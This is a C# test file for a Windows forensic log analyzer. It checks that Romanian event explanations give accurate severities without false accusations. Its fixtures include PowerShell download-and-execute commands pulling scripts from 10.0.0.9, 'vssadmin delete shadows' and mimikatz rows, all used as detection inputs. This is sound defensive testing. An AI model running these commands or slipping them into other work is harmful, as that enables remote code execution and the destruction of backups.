using System;
using System.Collections.Generic;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>The explanation of one event says what its fields hold: the right group, the right log, the rights that were really given, and no attack where none is seen.</summary>
    public class EventExplanationTests
    {
        private const string S32 = @"C:\Windows\System32\";
        private static ForensicEventAssessment Of(ParsedEvent e) => ForensicEventKnowledgeService.GetAssessment(e);
        private static string All(ForensicEventAssessment a) => string.Join("\n", a.TitleRo, a.ThreatScenarioRo, a.MitreTtpRo, a.ForensicDetailsRo, a.ContainmentPlaybookRo);

        // ---------------------------------------------------------------- groups

        [Fact]
        public void A_remote_desktop_group_is_not_called_administrative()
        {
            var a = Of(GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Remote Desktop Users", "S-1-5-32-555"));
            Assert.Contains("Remote Desktop Users", a.ThreatScenarioRo);
            Assert.Contains("S-1-5-21-1-2-3-1105", a.ThreatScenarioRo);
            Assert.Contains("admin.lab", a.ThreatScenarioRo);
            Assert.DoesNotContain("[-]", All(a));
            Assert.DoesNotContain("control total", All(a));
            Assert.DoesNotContain("drepturi depline", All(a));
            Assert.DoesNotContain("Privilegiat", a.TitleRo, StringComparison.OrdinalIgnoreCase);
            Assert.Equal("Scăzută", a.SeverityRo);
        }

        [Theory]
        [InlineData(4732, "Administratoren", "S-1-5-32-544", "drepturi depline pe calculator")]
        [InlineData(4728, "Domänen-Admins", "S-1-5-21-1-2-3-512", "drepturi depline în domeniu")]
        [InlineData(4756, "Schema Admins", "S-1-5-21-1-2-3-518", "drepturi depline în domeniu")]
        [InlineData(4756, "Enterprise Admins", "S-1-5-21-1-2-3-519", "drepturi depline în domeniu")]
        public void Only_the_administrators_groups_are_called_so_whatever_their_translated_name(int id, string group, string sid, string says)
        {
            var a = Of(Translated(GroupChanged(id, "CN=ana,CN=Users,DC=lab", "S-1-5-21-1-2-3-1105", group, sid)));
            Assert.Contains(says, a.ThreatScenarioRo);
            Assert.Contains(group, a.ThreatScenarioRo);
            Assert.Contains("„ana”", a.ThreatScenarioRo);
            Assert.Contains("T1098", a.MitreTtpRo);
            Assert.Equal("Medie", a.SeverityRo);
        }

        [Theory]
        [InlineData(4733, "Administrators", "S-1-5-32-544")]
        [InlineData(4729, "Vânzări", "S-1-5-21-1-2-3-1500")]
        public void An_account_taken_out_of_a_group_is_told_as_taken_out(int id, string group, string sid)
        {
            var a = Of(GroupChanged(id, "-", "S-1-5-21-1-2-3-1105", group, sid));
            Assert.Contains("scos", a.TitleRo);
            Assert.Contains($"din grupul „{group}”", a.ThreatScenarioRo);
            Assert.Contains("S-1-5-21-1-2-3-1105", a.ThreatScenarioRo);
            Assert.DoesNotContain("adăugat", All(a));
            Assert.Equal("Informativ", a.SeverityRo);
        }

        // ---------------------------------------------------------------- cleared logs

        [Fact]
        public void The_clearing_of_the_powershell_log_is_not_told_as_the_clearing_of_the_security_log()
        {
            var a = Of(LogCleared(104, "Windows PowerShell"));
            Assert.Contains("Windows PowerShell", a.ThreatScenarioRo);
            Assert.DoesNotContain("securitate", All(a), StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("Security", All(a));
            Assert.Contains("ana", a.ThreatScenarioRo);
            Assert.Equal("Medie", a.SeverityRo);
            Assert.Contains("(Security)", Of(LogCleared(1102, "Security")).ThreatScenarioRo);
        }

        [Fact]
        public void The_same_numbers_of_other_sources_are_not_told_as_cleared_logs_or_started_programs()
        {
            foreach (var e in new[]
                     {
                         Event(104, "Microsoft-Windows-TaskScheduler", "Microsoft-Windows-TaskScheduler/Operational", "Task Scheduler failed to log on.", Data(("TaskName", @"\Backup"))),
                         Event(1102, "Microsoft-Windows-TerminalServices-ClientActiveXCore", "Microsoft-Windows-TerminalServices-RDPClient/Operational", "The client has initiated a multi-transport connection.", Data(("Value", "SRV01"))),
                         Event(4697, "Contoso-Backup", "Application", "Job 4697 done.", Data(("Job", "x"))),
                         Event(4720, "Contoso-Backup", "Application", "Job 4720 done.", Data(("Job", "x"))),
                     })
            {
                // the text an earlier version stored with the event is not repeated
                e.OfficialDescription = "Jurnalul de evenimente de securitate a fost șters pe [LAB-PC].";
                var a = Of(e);
                Assert.True(!All(a).Contains("șters") && !All(a).Contains("golit") && !All(a).Contains("Cont ") && !All(a).Contains("erviciu"), $"{e.EventId} {e.ProviderName}: {All(a)}");
                Assert.Null(a.MitreTtpRo);
            }
        }

        // ---------------------------------------------------------------- logons

        [Fact]
        public void A_logon_is_told_by_its_type_without_naming_an_attack_tool()
        {
            foreach (var type in new[] { 2, 3, 4, 5, 7, 8, 9, 10, 11 })
            {
                var a = Of(LoggedOn("ana", type, type is 3 or 10 ? "10.0.0.5" : "-"));
                Assert.Contains("ana", a.ThreatScenarioRo);
                Assert.DoesNotContain("Mimikatz", All(a), StringComparison.OrdinalIgnoreCase);
                Assert.DoesNotContain("PTH", All(a));
                Assert.Null(a.MitreTtpRo);
                Assert.Equal(type is 9 or 10 ? "Atenție" : "Informativ", a.SeverityRo);
            }
            Assert.Contains("prin Remote Desktop", Of(LoggedOn("ana", 10, "10.0.0.5")).ThreatScenarioRo);
            Assert.Contains("10.0.0.5", Of(LoggedOn("ana", 10, "10.0.0.5")).ThreatScenarioRo);
        }

        [Fact]
        public void One_refused_logon_has_no_attacker_and_names_the_reason()
        {
            var a = Of(LogonFailed("ana", "10.0.0.5"));
            Assert.DoesNotContain("tacator", All(a));
            Assert.Contains("parolă greșită", a.ThreatScenarioRo);
            Assert.Contains("greșeală de tastare", a.ThreatScenarioRo);
            Assert.Equal("Informativ", a.SeverityRo);
            var disabled = Of(LogonFailed("ana", "10.0.0.5", subStatus: "0xc0000072"));
            Assert.Contains("cont dezactivat", disabled.ThreatScenarioRo);
            Assert.DoesNotContain("tastare", disabled.ThreatScenarioRo);
        }

        [Fact]
        public void Credentials_used_by_a_program_are_told_without_the_names_of_attack_tools()
        {
            var a = Of(Event(4648, Security, "Security", "A logon was attempted using explicit credentials.",
                Data(("SubjectUserSid", "S-1-5-18"), ("SubjectUserName", "LAB-PC$"), ("SubjectDomainName", "LAB"), ("SubjectLogonId", "0x3e7"), ("TargetUserName", "ana"), ("TargetDomainName", "LAB"),
                     ("TargetServerName", "localhost"), ("TargetInfo", "localhost"), ("ProcessId", "0x2f4"), ("ProcessName", S32 + "winlogon.exe"), ("IpAddress", "127.0.0.1"), ("IpPort", "0"))));
            Assert.Contains(@"LAB\ana", a.ThreatScenarioRo);
            Assert.Contains("winlogon.exe", a.ThreatScenarioRo);
            foreach (var word in new[] { "Cobalt", "CrackMapExec", "Pass-the-Hash", "PTH", "hacking", "izolați" }) Assert.DoesNotContain(word, All(a), StringComparison.OrdinalIgnoreCase);
            Assert.Equal("Informativ", a.SeverityRo);
        }

        [Fact]
        public void The_rights_given_at_a_logon_are_the_ones_in_the_event()
        {
            var some = Of(Event(4672, Security, "Security", "Special privileges assigned to new logon.",
                Data(("SubjectUserSid", "S-1-5-21-1-2-3-1104"), ("SubjectUserName", "backup.op"), ("SubjectDomainName", "LAB"), ("SubjectLogonId", "0x4"), ("PrivilegeList", "SeBackupPrivilege\r\n\t\t\tSeRestorePrivilege"))));
            Assert.Contains("SeBackupPrivilege, SeRestorePrivilege", some.ThreatScenarioRo);
            Assert.DoesNotContain("SeDebugPrivilege", All(some));
            Assert.DoesNotContain("SeTcbPrivilege", All(some));
            Assert.DoesNotContain("LSASS", All(some));
            Assert.DoesNotContain("depline", All(some));
            Assert.Equal("Informativ", some.SeverityRo);
            Assert.Null(some.MitreTtpRo);
        }

        // ---------------------------------------------------------------- programs, scripts, services, accounts

        [Fact]
        public void Ordinary_commands_are_not_called_threats()
        {
            var accused = OrdinaryCommands.All.Select(c => (c.Line, a: Of(Started(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent)))))
                .Where(x => x.a.SeverityRo is "Critică" or "Ridicată").Select(x => $"{x.a.SeverityRo} {x.a.TitleRo}: {x.Line}").ToList();
            Assert.True(accused.Count == 0, string.Join("\n", accused));
            var name = Of(Started(S32 + "notepad.exe", @"notepad.exe ""D:\Rapoarte\mimikatz bypass -enc whoami.txt"""));
            Assert.Equal("Informativ", name.SeverityRo);
            Assert.Null(name.MitreTtpRo);
            Assert.Contains("nu dovedește", name.ThreatScenarioRo);
        }

        [Fact]
        public void A_real_attack_command_is_still_told_as_one()
        {
            var a = Of(Started(S32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet", S32 + "cmd.exe"));
            Assert.Equal("Critică", a.SeverityRo);
            Assert.Contains("T1490", a.MitreTtpRo);
            // the page and the risk factors name the tactic in Romanian
            Assert.Equal("T1098 (Persistență)", Of(GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544")).MitreTtpRo);
            Assert.Equal("Evitarea apărării", new AnomalyDetectionEngine().DetectAnomalies([Started(@"C:\Users\Public\svchost.exe", "svchost.exe")]).Single(i => i.MitreTechniqueId == "T1036.005").MitreTacticName);
            Assert.Contains("vssadmin delete shadows /all /quiet", a.ThreatScenarioRo);
            Assert.Equal("Ridicată", Of(Script("IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a.ps1')")).SeverityRo);
            var masked = Of(Started(@"C:\Users\Public\svchost.exe", @"C:\Users\Public\svchost.exe -k netsvcs"));
            Assert.Contains("T1036.005", masked.MitreTtpRo);
            Assert.Equal("Ridicată", masked.SeverityRo);
        }

        [Fact]
        public void An_ordinary_script_is_not_red_and_a_missing_text_is_said_to_be_missing()
        {
            var a = Of(Script("# download the bypass list\r\nGet-ChildItem C:\\Rapoarte | Export-Csv D:\\lista.csv"));
            Assert.Equal("Informativ", a.SeverityRo);
            Assert.Contains("Get-ChildItem", a.ThreatScenarioRo);
            Assert.Contains("nu conține textul", Of(Event(4104, PowerShell, "Microsoft-Windows-PowerShell/Operational", "x", Data(("MessageNumber", "1"), ("ScriptBlockText", "")))).ThreatScenarioRo);
            var module = Of(Event(4103, PowerShell, "Microsoft-Windows-PowerShell/Operational", "x", Data(("ContextInfo", "Severity = Informational"), ("UserData", ""), ("Payload", "CommandInvocation(Get-Date): \"Get-Date\""))));
            Assert.Contains("Get-Date", module.ThreatScenarioRo);
            Assert.Equal("Informativ", module.SeverityRo);
        }

        [Fact]
        public void A_service_is_told_with_its_file_and_only_4697_names_who_installed_it()
        {
            var audit = Of(ServiceInstalledAudit("PrintHelper", @"C:\Program Files\Print\helper.exe"));
            Assert.Contains(@"C:\Program Files\Print\helper.exe", audit.ThreatScenarioRo);
            Assert.Contains(@"LAB\ana", audit.ThreatScenarioRo);
            Assert.Equal("Scăzută", audit.SeverityRo);
            var system = Of(ServiceInstalled("PrintHelper", @"C:\Program Files\Print\helper.exe"));
            Assert.Equal(audit.TitleRo, system.TitleRo);
            Assert.DoesNotContain("din contul", system.ThreatScenarioRo);
            Assert.DoesNotContain("LocalSystem", All(system));
        }

        [Fact]
        public void A_new_domain_account_is_not_called_local()
        {
            Assert.Contains("T1136.001", Of(AccountCreated("ion")).MitreTtpRo);
            var domain = Of(AccountCreated("ion", domain: "LAB"));
            Assert.Contains(@"LAB\ion", domain.ThreatScenarioRo);
            Assert.DoesNotContain("T1136.001", domain.MitreTtpRo);
            Assert.Equal("Medie", domain.SeverityRo);
        }

        // ---------------------------------------------------------------- steps, languages, other sources

        [Fact]
        public void No_explanation_starts_by_deleting_or_stopping_something()
        {
            foreach (var e in Samples())
                foreach (var word in new[] { "Kill-ProcessTree", "sc.exe delete", "Opriți imediat", "Eliminați imediat", "Unregister-ScheduledTask", "Remove-MpPreference", "logoff" })
                    Assert.DoesNotContain(word, Of(e).ContainmentPlaybookRo);
        }

        [Fact]
        public void The_explanation_is_the_same_in_every_language_of_windows()
        {
            foreach (var (english, translated) in Samples().Zip(Samples().Select(Translated)))
                Assert.Equal(All(Of(english)), All(Of(translated)));
        }

        [Fact]
        public void The_explanation_and_the_live_alert_tell_the_same_thing()
        {
            foreach (var e in Samples())
                if (new LiveSecurityMonitoringEngine().EvaluateLiveEvent(e) is { } alert) Assert.Equal(alert.Title, Of(e).TitleRo);
        }

        private static IEnumerable<ParsedEvent> Samples() =>
        [
            Started(S32 + "whoami.exe", "whoami /all"), Started(S32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet"), Started(S32 + "ping.exe", "ping 10.0.0.1"), Started(S32 + "ping.exe", null),
            Script("Get-Date"), Script("IEX (iwr http://10.0.0.9/a)"), ServiceInstalled("X", @"C:\Program Files\X\x.exe"), ServiceInstalledAudit("X", @"C:\Program Files\X\x.exe"),
            DriverLoaded(@"C:\Windows\System32\drivers\disk.sys"), DriverLoaded(@"C:\Users\Public\rtcore64.sys"), AccountCreated("ion"), AccountDeleted("ion"), LogCleared(1102, "Security"), LogCleared(104, "System"),
            GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544"), GroupChanged(4733, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544"),
            GroupChanged(4728, "CN=ana,DC=lab", "S-1-5-21-1-2-3-1105", "Vânzări", "S-1-5-21-1-2-3-1500", groupDomain: "LAB"),
            LoggedOn("ana", 2), LoggedOn("ana", 10, "10.0.0.5"), LogonFailed("ana", "10.0.0.5"), PrivilegesAssigned("admin.lab"),
        ];

        [Fact]
        public void The_english_text_of_the_external_source_is_labelled()
        {
            var e = Event(4634, Security, "Security", "An account was logged off.", Data(("TargetUserName", "ana"), ("LogonType", "2")));
            Assert.DoesNotContain("ngleză", Of(e).ThreatScenarioRo);
            (e.OfficialDescription, e.ReferenceUrl) = ("An account was logged off.", "https://learn.microsoft.com/");
            Assert.StartsWith("Descrierea sursei externe (în engleză): An account was logged off.", Of(e).ThreatScenarioRo);
        }

        // ---------------------------------------------------------------- rows of the triage tables

        private static ParsedEvent Row(int id, string provider, string xml, string level = "Info") =>
            new() { EventId = id, ProviderName = "Triage-" + provider, MachineName = Host, TimeCreated = T0, Level = level, Message = "[rând]", XmlData = xml };

        [Theory]
        [InlineData(20101, "DNSCache", "<DnsEntry><Record>www.exemplu.ru</Record><Data>10.0.0.8</Data></DnsEntry>", "Warning", "www.exemplu.ru")]
        [InlineData(20102, "KernelDriver", @"<Driver><Name>disk</Name><Path>C:\Windows\System32\drivers\disk.sys</Path><IsSigned>True</IsSigned><Signer>CN=Microsoft Windows</Signer></Driver>", "Info", "semnătură validă")]
        [InlineData(20102, "KernelDriver", @"<Driver><Name>disk</Name><Path>C:\Windows\System32\drivers\disk.sys</Path></Driver>", "Info", "Rândul nu arată dacă are o semnătură validă")]
        [InlineData(20103, "ScheduledTask", @"<Task><Name>OneDrive Standalone Update Task</Name><Action>%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe</Action><RunAs>ana</RunAs></Task>", "High", "OneDrive")]
        [InlineData(20104, "LocalAdmins", "<Admin><Name>LAB-PC\\ana</Name><SID>True</SID></Admin>", "Warning", "nu arată dacă este administrator")]
        [InlineData(20105, "DefenderExclusions", "<DefenderExclusion><Path>True</Path><Process>True</Process></DefenderExclusion>", "Critical", "nu numește o excludere")]
        [InlineData(20106, "FirewallRules", "<FirewallRule><Name>RemoteDesktop-UserMode-In-TCP</Name><Port>3389</Port><Program>%SystemRoot%\\system32\\svchost.exe</Program></FirewallRule>", "Warning", "permite sau blochează")]
        [InlineData(20107, "Processes", @"<Process><PID>4</PID><Name>msedge</Name><Path>C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe</Path><SHA256>N/A</SHA256></Process>", "Info", "msedge.exe")]
        [InlineData(20108, "Netstat", "<NetConnection><Local>10.0.0.4:50000</Local><Remote>10.0.0.8:443</Remote><State>Established</State><PID>44</PID></NetConnection>", "Info", "10.0.0.8:443")]
        [InlineData(20109, "PowerShellHistory", "<PSHistory><User>ana</User><Command>Invoke-Command -ComputerName SRV01 { Get-Date }</Command></PSHistory>", "High", "Invoke-Command")]
        [InlineData(20110, "UsbHistory", "<UsbDevice><Device>Disk&amp;Ven_X&amp;Prod_Y</Device><Serial>TESTSERIAL01&amp;0</Serial><FriendlyName>X Y USB Device</FriendlyName></UsbDevice>", "Info", "X Y USB Device")]
        [InlineData(20111, "ActiveSessions", "<Session><Name>rdp-tcp#1</Name><User>ana</User><State>Active</State></Session>", "Warning", "rdp-tcp#1")]
        [InlineData(20112, "NetRoutes", "<Route><Dest>0.0.0.0/0</Dest><NextHop>10.0.0.1</NextHop><Interface>Ethernet</Interface></Route>", "Info", "nu este o redirecționare")]
        public void A_row_of_a_triage_table_is_told_without_an_accusation(int id, string provider, string xml, string level, string says)
        {
            var a = Of(Row(id, provider, xml, level));
            Assert.Contains(says, a.ThreatScenarioRo);
            Assert.Null(a.MitreTtpRo);
            Assert.Equal("Informativ", a.SeverityRo);
        }

        [Fact]
        public void The_rows_that_need_attention_are_still_told()
        {
            var task = Of(Row(20103, "ScheduledTask", "<Task><Name>Updater</Name><Action>powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a')\"</Action><RunAs>SYSTEM</RunAs></Task>"));
            Assert.Equal("Ridicată", task.SeverityRo);
            Assert.Contains("Updater", task.ThreatScenarioRo);
            var temp = Of(Row(20103, "ScheduledTask", @"<Task><Name>Clean</Name><Action>powershell.exe -File C:\Windows\Temp\a.ps1</Action><RunAs>SYSTEM</RunAs></Task>"));
            Assert.Equal("Medie", temp.SeverityRo);
            Assert.Contains("T1053.005", temp.MitreTtpRo);
            Assert.Equal("Ridicată", Of(Row(20105, "DefenderExclusions", @"<DefenderExclusion><Path>C:\</Path><Process></Process></DefenderExclusion>")).SeverityRo);
            var tool = Of(Row(20105, "DefenderExclusions", @"<DefenderExclusion><Path>D:\SQLData</Path><Process></Process></DefenderExclusion>"));
            Assert.Equal("Medie", tool.SeverityRo);
            Assert.Contains(@"D:\SQLData", tool.ThreatScenarioRo);
            Assert.Contains("nu arată care", Of(Row(20105, "DefenderExclusions", "<DefenderExclusion><Path>System.String[]</Path><Process></Process></DefenderExclusion>")).ThreatScenarioRo);
            var unsigned = Of(Row(20102, "KernelDriver", @"<Driver><Name>x</Name><Path>C:\Windows\System32\drivers\x.sys</Path><IsSigned>False</IsSigned><Signer></Signer></Driver>", "Critical"));
            Assert.Equal("Medie", unsigned.SeverityRo);
            Assert.DoesNotContain("ootkit", All(unsigned));
            Assert.Equal("Ridicată", Of(Row(20107, "Processes", @"<Process><PID>9</PID><Name>mimikatz</Name><Path>D:\x\mimikatz.exe</Path><SHA256>N/A</SHA256></Process>")).SeverityRo);
            Assert.Equal("Scăzută", Of(Row(20101, "DNSCache", "<DnsEntry><Record>casa.duckdns.org</Record><Data>10.0.0.8</Data></DnsEntry>", "Warning")).SeverityRo);
        }

        [Fact]
        public void An_event_of_windows_with_the_number_of_a_triage_row_is_not_read_as_one()
        {
            var a = Of(Event(20106, "RemoteAccess", "System", "Unable to add the interface.", Data(("Name", "x"))));
            Assert.DoesNotContain("firewall", All(a), StringComparison.OrdinalIgnoreCase);
        }
    }
}
